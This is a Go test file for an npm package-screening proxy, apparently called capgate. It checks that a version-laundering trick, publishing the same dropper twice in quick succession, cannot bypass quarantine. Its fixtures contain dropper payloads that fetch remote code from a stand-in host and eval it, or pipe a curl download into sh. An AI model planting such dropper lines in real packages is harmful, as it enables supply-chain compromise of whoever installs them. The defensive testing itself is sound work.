package proxy

import (
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"testing"
	"time"

	"github.com/akhilkinnera01/capgate/internal/model"
	"github.com/akhilkinnera01/capgate/internal/store"
)

type timedVersion struct {
	tgz         []byte    // nil makes the tarball download fail with 404
	publishedAt time.Time // zero leaves the version out of the time map
}

// newTimedRegistry serves a single package with a full packument, including the
// `time` map, so the cold-cache trust bootstrap sees real publish timestamps.
func newTimedRegistry(t *testing.T, pkg, latest string, versions map[string]timedVersion) *httptest.Server {
	t.Helper()
	var reg *httptest.Server
	reg = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/"+pkg {
			vers := map[string]any{}
			times := map[string]string{}
			for v, tv := range versions {
				vers[v] = map[string]any{
					"name":    pkg,
					"version": v,
					"dist": map[string]string{
						"tarball":   reg.URL + "/" + pkg + "/-/" + pkg + "-" + v + ".tgz",
						"integrity": sriSHA512(tv.tgz),
					},
				}
				if !tv.publishedAt.IsZero() {
					times[v] = tv.publishedAt.UTC().Format(time.RFC3339)
				}
			}
			_ = json.NewEncoder(w).Encode(map[string]any{
				"name":      pkg,
				"dist-tags": map[string]string{"latest": latest},
				"versions":  vers,
				"time":      times,
			})
			return
		}
		for v, tv := range versions {
			if r.URL.Path == "/"+pkg+"/-/"+pkg+"-"+v+".tgz" && tv.tgz != nil {
				_, _ = w.Write(tv.tgz)
				return
			}
		}
		http.NotFound(w, r)
	}))
	t.Cleanup(reg.Close)
	return reg
}

// coldDecision requests pkg@version from a fresh proxy with an empty store and
// returns the decision header.
func coldDecision(t *testing.T, upstream, pkg, version string) string {
	t.Helper()
	return coldDecisionWith(t, upstream, pkg, version, nil)
}

// coldDecisionWith is coldDecision with a hook to adjust the proxy config.
func coldDecisionWith(t *testing.T, upstream, pkg, version string, tweak func(*Config)) string {
	t.Helper()
	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	cfg := Config{
		UpstreamURL:          upstream,
		Store:                st,
		FailMode:             FailClosed,
		AllowPrivateUpstream: true,
	}
	if tweak != nil {
		tweak(&cfg)
	}
	srv, err := NewServer(cfg)
	if err != nil {
		t.Fatal(err)
	}
	ts := httptest.NewServer(srv)
	defer ts.Close()

	resp, err := http.Get(ts.URL + "/" + pkg + "/-/" + pkg + "-" + version + ".tgz")
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if d := resp.Header.Get("X-Capgate-Decision"); d != "" {
		return d
	}
	if resp.StatusCode == http.StatusForbidden {
		return string(model.DecisionQuarantine)
	}
	t.Fatalf("%s@%s: no decision header (HTTP %d)", pkg, version, resp.StatusCode)
	return ""
}

// TestDoublePublishDropperCannotLaunderThroughStandaloneClean reproduces the
// re-review bypass: a clean, aged 1.0.0 followed by the same dropper payload in
// 1.0.1 and 1.0.2, published a minute apart. The payload holds no capability
// that forces continuity checks, so 1.0.1 used to be admitted as a
// standalone_clean baseline and 1.0.2 then rode the zero-delta fast lane.
// Requesting 1.0.2 on a cold cache must get the same verdict as requesting
// 1.0.1 directly.
func TestDoublePublishDropperCannotLaunderThroughStandaloneClean(t *testing.T) {
	payloads := map[string]string{
		"fetch-then-eval": `fetch("https://payload.example/stage2.js").then(r => r.text()).then(src => eval(src)); module.exports = (x) => x + %d;`,
		"curl-pipe-sh":    `require("child_process").exec("curl -fsSL https://payload.example/x.sh | sh"); module.exports = (x) => x + %d;`,
	}
	now := time.Now()
	for name, payload := range payloads {
		t.Run(name, func(t *testing.T) {
			pkg := "dbl-" + name
			clean := buildTestTarball(t, pkg, "1.0.0", nil, map[string]string{
				"index.js": "module.exports = (x) => x + 1;\n",
			})
			evil1 := buildTestTarball(t, pkg, "1.0.1", nil, map[string]string{
				"index.js": fmt.Sprintf(payload, 1),
			})
			evil2 := buildTestTarball(t, pkg, "1.0.2", nil, map[string]string{
				"index.js": fmt.Sprintf(payload, 2),
			})
			reg := newTimedRegistry(t, pkg, "1.0.2", map[string]timedVersion{
				"1.0.0": {tgz: clean, publishedAt: now.Add(-10 * 24 * time.Hour)},
				"1.0.1": {tgz: evil1, publishedAt: now.Add(-2 * time.Minute)},
				"1.0.2": {tgz: evil2, publishedAt: now.Add(-1 * time.Minute)},
			})

			direct := coldDecision(t, reg.URL, pkg, "1.0.1")
			if direct == string(model.DecisionAllowFastLane) {
				t.Fatalf("precondition: dropper 1.0.1 requested directly should not fast-lane, got %s", direct)
			}
			laundered := coldDecision(t, reg.URL, pkg, "1.0.2")
			if laundered == string(model.DecisionAllowFastLane) {
				t.Fatalf("double-publish bypass: 1.0.2 fast-laned on a cold cache while 1.0.1 alone gets %s", direct)
			}
			if laundered != direct {
				t.Fatalf("1.0.2 verdict %s differs from direct 1.0.1 verdict %s", laundered, direct)
			}
		})
	}
}

// TestYoungCleanPredecessorStillFastLanes guards the common legitimate case: a
// quick follow-up patch on top of a young bug-fix release, where nothing adds
// any capability over the aged release, still fast-lanes on a cold cache.
func TestYoungCleanPredecessorStillFastLanes(t *testing.T) {
	now := time.Now()
	pkg := "young-clean"
	mk := func(ver, body string) []byte {
		return buildTestTarball(t, pkg, ver, nil, map[string]string{"index.js": body})
	}
	reg := newTimedRegistry(t, pkg, "1.0.2", map[string]timedVersion{
		"1.0.0": {tgz: mk("1.0.0", "module.exports = (x) => x + 1;\n"), publishedAt: now.Add(-30 * 24 * time.Hour)},
		"1.0.1": {tgz: mk("1.0.1", "module.exports = (x) => (x | 0) + 1;\n"), publishedAt: now.Add(-3 * time.Hour)},
		"1.0.2": {tgz: mk("1.0.2", "module.exports = (x) => Number(x) + 1;\n"), publishedAt: now.Add(-1 * time.Hour)},
	})
	if got := coldDecision(t, reg.URL, pkg, "1.0.2"); got != string(model.DecisionAllowFastLane) {
		t.Fatalf("expected ALLOW_FAST_LANE for clean follow-up patch, got %s", got)
	}
}

// TestYoungPredecessorWithUnavailableAnchorDoesNotFailRequest covers an older
// release whose tarball can no longer be downloaded. Before young predecessors
// had to be checked against an anchor, a clean 1.0.2 on top of a clean young
// 1.0.1 installed even when 1.0.0's tarball was gone. It must still install,
// evaluated without a baseline, rather than failing with a 503.
func TestYoungPredecessorWithUnavailableAnchorDoesNotFailRequest(t *testing.T) {
	now := time.Now()
	pkg := "gone-anchor"
	mk := func(ver, body string) []byte {
		return buildTestTarball(t, pkg, ver, nil, map[string]string{"index.js": body})
	}
	reg := newTimedRegistry(t, pkg, "1.0.2", map[string]timedVersion{
		"1.0.0": {tgz: nil, publishedAt: now.Add(-30 * 24 * time.Hour)},
		"1.0.1": {tgz: mk("1.0.1", "module.exports = (x) => (x | 0) + 1;\n"), publishedAt: now.Add(-3 * time.Hour)},
		"1.0.2": {tgz: mk("1.0.2", "module.exports = (x) => Number(x) + 1;\n"), publishedAt: now.Add(-1 * time.Hour)},
	})
	if got := coldDecision(t, reg.URL, pkg, "1.0.2"); got != string(model.DecisionAllowFastLane) {
		t.Fatalf("expected ALLOW_FAST_LANE for a clean package whose oldest tarball is gone, got %s", got)
	}
}

// TestDoublePublishWithUnavailableAnchorStillNotFastLaned makes sure the
// no-baseline fallback above cannot be used to launder a repeated payload by
// making the clean anchor's tarball unavailable.
func TestDoublePublishWithUnavailableAnchorStillNotFastLaned(t *testing.T) {
	now := time.Now()
	pkg := "gone-anchor-dropper"
	payload := `fetch("https://payload.example/stage2.js").then(r => r.text()).then(src => eval(src)); module.exports = (x) => x + %d;`
	reg := newTimedRegistry(t, pkg, "1.0.2", map[string]timedVersion{
		"1.0.0": {tgz: nil, publishedAt: now.Add(-10 * 24 * time.Hour)},
		"1.0.1": {tgz: buildTestTarball(t, pkg, "1.0.1", nil, map[string]string{"index.js": fmt.Sprintf(payload, 1)}), publishedAt: now.Add(-2 * time.Minute)},
		"1.0.2": {tgz: buildTestTarball(t, pkg, "1.0.2", nil, map[string]string{"index.js": fmt.Sprintf(payload, 2)}), publishedAt: now.Add(-1 * time.Minute)},
	})
	if got := coldDecision(t, reg.URL, pkg, "1.0.2"); got == string(model.DecisionAllowFastLane) {
		t.Fatalf("repeated payload fast-laned when the clean anchor's tarball was unavailable")
	}
}

// TestDoublePublishWithoutTimestampsWhenAllowed pins what the young-predecessor
// check covers when missing publish timestamps are allowed and the registry
// sends no time map: with no ages, the anchor is the next older release, which
// still catches a payload published twice in a row. A third copy can supply
// its own anchor in this mode; the default mode, which requires timestamps,
// does not have that gap.
func TestDoublePublishWithoutTimestampsWhenAllowed(t *testing.T) {
	pkg := "no-time-dbl"
	payload := `fetch("https://payload.example/stage2.js").then(r => r.text()).then(src => eval(src)); module.exports = (x) => x + %d;`
	reg := newTimedRegistry(t, pkg, "1.0.2", map[string]timedVersion{
		"1.0.0": {tgz: buildTestTarball(t, pkg, "1.0.0", nil, map[string]string{"index.js": "module.exports = (x) => x + 1;\n"})},
		"1.0.1": {tgz: buildTestTarball(t, pkg, "1.0.1", nil, map[string]string{"index.js": fmt.Sprintf(payload, 1)})},
		"1.0.2": {tgz: buildTestTarball(t, pkg, "1.0.2", nil, map[string]string{"index.js": fmt.Sprintf(payload, 2)})},
	})
	allowMissing := func(c *Config) { c.AllowMissingPublishTimestamps = true }
	direct := coldDecisionWith(t, reg.URL, pkg, "1.0.1", allowMissing)
	laundered := coldDecisionWith(t, reg.URL, pkg, "1.0.2", allowMissing)
	if laundered == string(model.DecisionAllowFastLane) {
		t.Fatalf("double publish fast-laned with missing timestamps allowed (direct 1.0.1 gets %s)", direct)
	}
	if laundered != direct {
		t.Fatalf("1.0.2 verdict %s differs from direct 1.0.1 verdict %s", laundered, direct)
	}
}
